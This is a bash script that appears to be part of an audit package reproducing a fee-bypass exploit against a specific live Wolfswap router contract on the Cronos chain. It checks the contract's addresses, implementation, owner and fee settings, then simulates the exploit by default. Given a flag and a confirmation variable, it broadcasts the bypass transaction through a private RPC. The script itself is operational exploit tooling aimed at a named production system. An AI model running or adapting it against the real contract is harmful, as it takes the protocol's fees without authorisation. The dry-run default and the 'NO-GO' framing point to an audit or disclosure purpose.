#!/usr/bin/env bash
# EX-245 Wolfswap fee-bypass reproduction (Cronos chain id 25). NO-GO audit package.
# Default: preflight + DRY-RUN simulation (NO broadcast).
# Broadcast requires BOTH --broadcast AND CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX245.
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; elif [ -n "${1:-}" ]; then echo "usage: $0 [--broadcast]"; exit 2; fi
: "${RPC_URL:?set RPC_URL (Cronos chain 25 RPC; never key-bearing in files)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never echo or store)}"
AMOUNT_IN_WEI="${AMOUNT_IN_WEI:-100000000000000000000}"
AMOUNT_OUT_TOTAL="${AMOUNT_OUT_TOTAL:-1}"
export AMOUNT_IN_WEI AMOUNT_OUT_TOTAL

ROUTER=0xeC68090566397DCC37e54B30Cc264B2d68CF0489
EXPECTED_IMPL=5f473ec1a13099aeda99185da3559f083db5e99f
EXPECTED_OWNER=0xfbff4df52bd43d7abc1fd9c5a9a29b856c4866c5
FEE_COLLECTOR=0x580837bf30d5e3ec24c409887e809ffd11ef4bed
IMPL_SLOT=0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc

CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN_ID" = "25" ] || { echo "ABORT: chain id $CHAIN_ID != 25"; exit 1; }
[ "$(cast codesize "$ROUTER" --rpc-url "$RPC_URL")" != "0" ] || { echo "ABORT: router has no code"; exit 1; }
SLOT=$(cast storage "$ROUTER" "$IMPL_SLOT" --rpc-url "$RPC_URL"); IMPL="${SLOT: -40}"; IMPL="${IMPL,,}"
[ "$IMPL" = "$EXPECTED_IMPL" ] || { echo "ABORT: impl $IMPL != $EXPECTED_IMPL"; exit 1; }
OWNER=$(cast call "$ROUTER" "owner()(address)" --rpc-url "$RPC_URL" | awk '{print $1}'); OWNER="${OWNER,,}"
[ "$OWNER" = "$EXPECTED_OWNER" ] || { echo "ABORT: owner $OWNER != $EXPECTED_OWNER"; exit 1; }
FEE=$(cast call "$ROUTER" "Fee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
[ "$FEE" = "50" ] || { echo "ABORT: Fee $FEE != 50"; exit 1; }
FC=$(cast call "$ROUTER" "FeeCollector()(address)" --rpc-url "$RPC_URL" | awk '{print $1}'); FC="${FC,,}"
[ "$FC" = "$FEE_COLLECTOR" ] || { echo "ABORT: FeeCollector $FC != $FEE_COLLECTOR"; exit 1; }
VER=$(cast call "$ROUTER" "version()(string)" --rpc-url "$RPC_URL" | tr -d '"')
[ "$VER" = "0.1.24" ] || { echo "ABORT: version $VER != 0.1.24"; exit 1; }
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
BAL=$(cast balance "$SENDER" --rpc-url "$RPC_URL")
python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>=int(sys.argv[2]) else 1)' "$BAL" "$AMOUNT_IN_WEI" || { echo "ABORT: sender CRO $BAL < AMOUNT_IN_WEI $AMOUNT_IN_WEI"; exit 1; }
echo "PREFLIGHT chain=25 block=$(cast block-number --rpc-url "$RPC_URL") sender=$SENDER router=$ROUTER impl=$IMPL owner=$OWNER feeBps=$FEE feeCollector=$FC version=$VER amountInWei=$AMOUNT_IN_WEI amountOutTotal=$AMOUNT_OUT_TOTAL senderCRO=$BAL"
echo "NOTE (NO-GO): bypassing the 0.5% fee on your own swap is avoided protocol fee, not cash profit; direct VVS swap gives same gross output; actual swap loses VVS 0.3% fee/slippage + gas."
if [ "$MODE" = "broadcast" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES_I_UNDERSTAND_EX245" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX245"; exit 1; }
  BRPC="${BROADCAST_RPC_URL:-${PRIVATE_RPC_URL:-$RPC_URL}}"
  if [ -z "${BROADCAST_RPC_URL:-}" ] && [ -z "${PRIVATE_RPC_URL:-}" ] && [ "${ALLOW_PUBLIC_RPC:-NO}" != "YES" ]; then
    echo "ABORT: set PRIVATE_RPC_URL/BROADCAST_RPC_URL (own/private Cronos RPC) or ALLOW_PUBLIC_RPC=YES"; exit 1
  fi
  echo "BROADCAST via configured RPC (Cronos has no canonical private mempool; use own/private RPC)"
  forge script script/FeeBypass.s.sol:FeeBypass --rpc-url "$BRPC" --broadcast -vvv
else
  echo "DRY-RUN (simulation only, no broadcast)"
  forge script script/FeeBypass.s.sol:FeeBypass --rpc-url "${SIM_RPC_URL:-$RPC_URL}" -vv
fi
